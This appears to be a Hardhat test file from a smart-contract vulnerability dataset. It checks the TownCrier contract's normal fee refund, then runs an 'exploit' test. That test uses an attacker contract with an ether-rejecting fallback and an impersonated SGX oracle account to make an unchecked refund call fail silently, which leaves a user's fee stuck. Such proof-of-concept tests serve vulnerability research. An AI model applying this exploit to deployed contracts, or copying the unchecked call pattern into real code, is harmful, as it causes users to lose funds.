const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

const SGX_ADDRESS = "0x18513702cCd928F2A3eb63d900aDf03c9cc81593";

const artifactPath = path.join(
  __dirname,
  "../../artifacts/contracts/dataset/unchecked_low_level_calls/0x89c1b3807d4c67df034fffb62f3509561218d30b.sol/TownCrier.json"
);

describe("TownCrier unchecked_low_level_calls", function () {
  async function deployTownCrier() {
    const json = JSON.parse(fs.readFileSync(artifactPath));
    const F = await ethers.getContractFactory(json.abi, json.bytecode);
    const tc = await F.deploy();
    await tc.waitForDeployment();
    return tc;
  }

  it("functional check", async function () {
    const [owner, user] = await ethers.getSigners();
    const tc = await deployTownCrier();
    const tcAddr = await tc.getAddress();

    const minFee = await tc.MIN_FEE();
    const cancellationFee = await tc.CANCELLATION_FEE();
    const fee = minFee; // >= MIN_FEE and >= CANCELLATION_FEE

    // Honest user deposits by making a request.
    const reqTx = await tc
      .connect(user)
      .request(1, user.address, "0x00000000", 0, [], { value: fee });
    await expect(reqTx).to.not.be.reverted;

    // Funds are now held by the contract.
    expect(await ethers.provider.getBalance(tcAddr)).to.equal(fee);

    const userBefore = await ethers.provider.getBalance(user.address);

    // Honest user withdraws (cancels) their own request and gets refunded
    // fee - CANCELLATION_FEE.
    const cancelTx = await tc.connect(user).cancel(1);
    const rcpt = await cancelTx.wait();
    await expect(cancelTx).to.not.be.reverted;

    const gasCost = rcpt.gasUsed * rcpt.gasPrice;
    const userAfter = await ethers.provider.getBalance(user.address);

    // User got back fee - CANCELLATION_FEE (minus gas).
    expect(userAfter).to.equal(userBefore + (fee - cancellationFee) - gasCost);

    // Contract retains only the cancellation fee.
    expect(await ethers.provider.getBalance(tcAddr)).to.equal(cancellationFee);
  });

  it("exploit", async function () {
    const tc = await deployTownCrier();
    const tcAddr = await tc.getAddress();

    const minFee = await tc.MIN_FEE();
    const fee = minFee; // exactly MIN_FEE -> callbackGas numerator is 0

    // Deploy the attacker (a requester whose fallback rejects ether).
    const AttackerF = await ethers.getContractFactory(
      "contracts/llm/0x89c1b3807d4c67df034fffb62f3509561218d30b_attack.sol:Attacker"
    );
    const attacker = await AttackerF.deploy(tcAddr);
    await attacker.waitForDeployment();
    const attackerAddr = await attacker.getAddress();

    // Attacker funds and submits a legitimate request (requestId == 1).
    await (await attacker.makeRequest(1, [], { value: fee })).wait();

    expect(await ethers.provider.getBalance(tcAddr)).to.equal(fee);
    expect(await ethers.provider.getBalance(attackerAddr)).to.equal(0n);

    // Read the stored paramsHash so SGX's delivery is accepted.
    const req = await tc.requests(1);
    const paramsHash = req[4];

    // Impersonate the hard-coded SGX account and fund it for gas.
    await network.provider.request({
      method: "hardhat_impersonateAccount",
      params: [SGX_ADDRESS],
    });
    await network.provider.send("hardhat_setBalance", [
      SGX_ADDRESS,
      "0x56BC75E2D63100000", // 100 ether
    ]);
    const sgx = await ethers.getSigner(SGX_ADDRESS);

    const before = await ethers.provider.getBalance(tcAddr);

    // error >= 2 triggers the error-refund branch:
    //   requests[id].requester.call.gas(2300).value(fee)();   <-- unchecked
    // The attacker's fallback reverts, so the refund silently fails. On the
    // VULNERABLE contract this transaction still succeeds and the request is
    // marked delivered. On a FIXED contract (return value checked) this call
    // reverts, so the line below throws and the test fails.
    await tc
      .connect(sgx)
      .deliver(1, paramsHash, 2, ethers.ZeroHash, { gasPrice: 1000000000 });

    const after = await ethers.provider.getBalance(tcAddr);
    const reqAfter = await tc.requests(1);

    // Attack succeeded: the refund silently failed, yet the request was
    // consumed/marked delivered and the victim's fee is permanently stuck
    // in the contract (lost funds).
    expect(after).to.equal(before);                 // fee still stuck
    expect(after).to.equal(fee);                    // nothing refunded
    expect(reqAfter[1]).to.equal(0n);               // fee flag == DELIVERED
    expect(await ethers.provider.getBalance(attackerAddr)).to.equal(0n); // victim got nothing back
  });
});
